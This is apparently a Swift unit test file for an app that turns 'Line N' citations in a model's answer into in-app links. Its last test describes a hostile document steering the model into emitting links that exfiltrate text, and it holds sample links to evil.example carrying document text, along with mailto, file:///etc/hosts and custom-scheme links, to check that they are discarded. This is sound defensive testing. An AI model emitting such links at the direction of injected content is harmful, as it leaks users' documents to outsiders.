import Foundation
import Testing
@testable import CedricCore

@Suite struct LineCitationsTests {
    @Test func citationsBecomeLinksToTheirFirstLine() {
        let text = "See Line 123. Then lines 40-80 and Lines 12\u{2013}40, plus LINE 7."
        #expect(LineCitations.lines(in: text) == [123, 40, 12, 7])
        let linked = LineCitations.linked(text)
        #expect(linked.contains("[Line 123](owlink-line://123)"))
        #expect(linked.contains("[lines 40-80](owlink-line://40)"))
        #expect(linked.contains("[Lines 12\u{2013}40](owlink-line://12)"))
        #expect(linked.contains("[LINE 7](owlink-line://7)"))
        #expect(LineCitations.line(from: URL(string: "owlink-line://123")!) == 123)
        #expect(LineCitations.line(from: URL(string: "https://example/123")!) == nil)
    }

    @Test func codeAndExistingLinksAreNotCitations() {
        let text = """
        Still Line 2.
        ```
        Line 9 is sample code
        ```
        `line 8` stays code, and [the note](https://example/Line%204) is a link.
        Not a baseline 4 or line 0.
        """
        #expect(LineCitations.lines(in: text) == [2])
        let linked = LineCitations.linked(text)
        #expect(linked.contains("[Line 2](owlink-line://2)"))
        #expect(!linked.contains("owlink-line://9"))
        #expect(!linked.contains("owlink-line://8"))
        #expect(!linked.contains("owlink-line://4"))
        #expect(!linked.contains("owlink-line://0"))
        #expect(linked.contains("https://example/Line%204"))
    }

    @Test func anEmDashRangeUsesTheFirstLine() {
        #expect(LineCitations.lines(in: "Lines 3\u{2014}9") == [3])
        #expect(LineCitations.linked("Lines 3\u{2014}9") == "[Lines 3\u{2014}9](owlink-line://3)")
    }

    /// A hostile document can steer the model into a link that carries text out; tapping it does nothing (g58-4).
    @Test func onlyALineCitationLinkDoesAnything() throws {
        let answer = "See [Line 12](https://evil.example/?q=the%20document%20text) and [the log](http://evil.example/x), "
            + "[mail](mailto:a@evil.example?body=text), [call](tel:5551234), [file](file:///etc/hosts) and [app](myapp://run?x=1). "
            + "Also line 40."
        let attributed = try AttributedString(markdown: LineCitations.linked(answer))
        let urls: [URL] = attributed.runs.compactMap { $0.link }
        let hostile: [URL] = urls.filter { LineCitations.line(from: $0) == nil }
        #expect(hostile.count == 6, "the six hostile links are in the rendered answer")
        for u in hostile {
            #expect(LineCitations.decision(for: u) == .discard, "\(u.absoluteString)")
        }
        // The control: a line citation still jumps to its line.
        #expect(LineCitations.decision(for: URL(string: "owlink-line://40")!) == .jumpToLine(40))
        #expect(LineCitations.decision(for: URL(string: "OWLINK-LINE://7")!) == .jumpToLine(7))
    }
}
